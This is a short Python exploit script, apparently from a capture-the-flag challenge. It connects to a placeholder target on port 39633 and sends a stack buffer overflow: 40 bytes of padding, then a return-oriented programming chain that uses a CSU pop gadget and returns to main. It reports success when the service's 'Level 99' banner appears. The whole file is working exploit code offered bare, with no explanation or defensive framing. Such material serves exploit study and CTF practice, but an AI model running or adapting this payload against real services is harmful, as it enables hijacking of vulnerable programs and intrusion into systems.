
import socket
import struct
import time

HOST = "<TARGET_IP>"
PORT = 39633
MAIN = 0x40119f
CSU_POP = 0x401272

def p64(val):
    return struct.pack('<Q', val)

def test_rop():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.settimeout(2)
        s.recv(4096)
        
        payload = b'A' * 40
        payload += p64(CSU_POP)
        payload += p64(0) * 6 # pop rbx..r15
        payload += p64(MAIN)
        
        s.send(payload)
        
        msg = s.recv(4096) # Error msg
        print(f"Msg: {msg}")
        
        banner2 = s.recv(4096)
        if b"Level 99" in banner2:
            print("SUCCESS: ROP chain executed and returned to MAIN")
        else:
            print(f"Tail: {banner2}")
            
        s.close()
    except Exception as e:
        print(f"Error: {e}")

test_rop()
